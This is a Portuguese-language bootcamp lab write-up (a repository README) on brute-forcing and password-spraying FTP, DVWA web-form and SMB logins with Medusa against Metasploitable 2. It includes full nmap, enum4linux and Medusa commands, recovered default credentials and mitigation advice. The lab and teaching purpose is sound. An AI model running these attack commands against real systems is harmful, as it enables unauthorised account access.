//Este documento foi construído com o auxílio do DIO Agent, mentor com IA apresentado no início do bootcamp Santander - Cibersegurança do Zero à Prática, que acompanhou passo a passo a execução do laboratório, a validação dos testes e a organização deste repositório//


# Ataque de Força Bruta com Medusa em Ambiente Controlado (DIO)

Projeto prático desenvolvido durante o bootcamp **Santander - Cibersegurança do Zero à Prática** da [DIO](https://www.dio.me/), com o objetivo de simular cenários de ataque de força bruta e *password spraying* usando **Kali Linux** e **Medusa** contra o ambiente vulnerável **Metasploitable 2 / DVWA**, além de documentar evidências e medidas de prevenção.

>  **Aviso Ético:** Todos os testes documentados neste repositório foram realizados exclusivamente em ambiente de laboratório controlado e isolado, apenas para fins educacionais.

---

## 1. Configuração do Ambiente (Laboratório)

- **Virtualizador:** Oracle VirtualBox (rede isolada na faixa `10.0.2.x`)
- **Máquina Atacante (Kali Linux):** `10.0.2.4`
- **Máquina Alvo (Metasploitable 2):** `10.0.2.3`
- **Ferramentas utilizadas:** Nmap, Medusa v2.3, Enum4linux, cliente FTP e navegador (DevTools)

### Reconhecimento com Nmap

Antes de iniciar os testes de senha, foi executada uma varredura com detecção de versões (`nmap -sV 10.0.2.3`) para confirmar a comunicação entre as VMs e identificar os serviços ativos — confirmando as portas **21 (FTP)**, **80 (HTTP / DVWA)** e **139/445 (SMB / Samba)** abertas.

![Reconhecimento com Nmap](./images/01-reconhecimento-nmap.jpg)

---

## 2. Cenário 1 — Força Bruta em FTP

Teste automatizado contra o serviço `vsftpd` (porta 21) utilizando listas curtas de usuários (`-U`) e senhas (`-P`), com 6 threads simultâneas (`-t 6`) no módulo `ftp` (`-M ftp`).

- **Wordlists utilizadas:** [`users.txt`](./wordlists/users.txt) e [`pass.txt`](./wordlists/pass.txt)
- **Comando executado:**
```bash
medusa -h 10.0.2.3 -U users.txt -P pass.txt -M ftp -t 6
```
- **Resultado encontrado:** `User: msfadmin` | `Password: msfadmin` (`[SUCCESS]`)

![Força bruta em FTP com Medusa](./images/02-medusa-ftp.jpg)

- **Validação de acesso:** Acesso confirmado via cliente `ftp 10.0.2.3` com resposta `230 Login successful.` usando a credencial `msfadmin:msfadmin`.

![Validação de acesso no FTP](./images/03-validacao-ftp.png)

---

## 3. Cenário 2 — Automação em Formulário Web (DVWA)

Ao inspecionar as requisições pelo DevTools do navegador (`F12 > Network`), observou-se que a tela de login principal (`dvwa/login.php`) responde com redirecionamento HTTP `302`, enquanto o módulo `web-form` do Medusa v2.3 espera resposta **HTTP `200 OK`**. Por isso, o teste foi direcionado à aba **Brute Force** (`dvwa/vulnerabilities/brute/`) com segurança configurada em `low`, passando os cookies da sessão autenticada (`PHPSESSID` e `security=low`), o método `get` em `FORM-DATA` e a mensagem exata de erro em `DENY-SIGNAL`.

![Inspeção do formulário DVWA](./images/04-dvwa-inspecao.png)

- **Wordlists utilizadas:** [`users.txt`](./wordlists/users.txt) e [`pass.txt`](./wordlists/pass.txt)
- **Comando executado:**
```bash
medusa -h 10.0.2.3 -U users.txt -P pass.txt -M web-form -m FORM:"dvwa/vulnerabilities/brute/" -m FORM-DATA:"get?username=&password=&Login=Login" -m DENY-SIGNAL:"Username and/or password incorrect." -m CUSTOM-HEADER:"Cookie: PHPSESSID=1e9790a9a9677ce54c01d10b4d13b620; security=low"
```
- **Resultado encontrado:** `User: admin` | `Password: password` (`[SUCCESS]`)

![Força bruta em formulário Web DVWA com Medusa](./images/05-medusa-dvwa.jpg)

---

## 4. Cenário 3 — Enumeração e Ataque em SMB

Primeiro foi realizada a enumeração anônima no servidor Samba com o `enum4linux`, que listou 35 contas do sistema e compartilhamentos expostos. A partir dessa coleta, foi montada a lista [`smb_users.txt`](./wordlists/smb_users.txt) com 8 contas relevantes (`root`, `user`, `msfadmin`, `service`, `postgres`, `backup`, `mysql`, `ftp`).

Em seguida, foi feito um teste inicial de *password spraying* com senha única (`-p password`), que não retornou correspondência, e depois com a lista curta [`pass.txt`](./wordlists/pass.txt) (`-P`), identificando acesso válido inclusive ao compartilhamento administrativo `ADMIN$`.

- **Enumeração de usuários realizada:**
```bash
enum4linux -a 10.0.2.3
```
- **Wordlists utilizadas:** [`smb_users.txt`](./wordlists/smb_users.txt) e [`pass.txt`](./wordlists/pass.txt)
- **Comandos executados:**
```bash
# Tentativa com senha única (password spraying)
medusa -h 10.0.2.3 -U smb_users.txt -p password -M smbnt

# Teste com wordlist curta de senhas
medusa -h 10.0.2.3 -U smb_users.txt -P pass.txt -M smbnt
```
- **Resultado encontrado:** `User: msfadmin` | `Password: msfadmin` (`[SUCCESS (ADMIN$ - Access Allowed)]`)

![Ataque em SMB com Medusa](./images/06-medusa-smb.jpg)

---

## 5. Medidas de Mitigação e Recomendações

Com base nos cenários simulados em laboratório, as seguintes práticas ajudam a prevenir ou reduzir o impacto desse tipo de ataque em ambientes reais:

- **Ocultação de versões e banners expostos:** Reduzir a exposição de versões de serviços em portas abertas (como observado na fase de reconhecimento com `nmap -sV`), dificultando o mapeamento de vulnerabilidades conhecidas.
- **Aplicação contínua de atualizações (Patching):** Manter sistemas operacionais, servidores web e serviços de rede sempre atualizados com correções de segurança.
- **Política de senhas fortes e troca periódica:** Evitar credenciais padrão ou previsíveis (como `msfadmin:msfadmin` e `admin:password`) e realizar a rotação regular de senhas.
- **Autenticação Multifator (MFA):** Exigir um segundo fator de autenticação impede o acesso mesmo nos casos em que a senha seja descoberta por força bruta ou *password spraying*.

---

## 6. Aprendizados

A principal lição prática deste desafio foi compreender que **nenhum sistema está completamente imune a ataques ou invasões**. O papel de quem atua em cibersegurança é reduzir a superfície de ataque, dificultar ao máximo a exploração — com boas práticas, senhas fortes, atualizações e controles de acesso — e buscar identificar e corrigir vulnerabilidades o mais rápido possível.
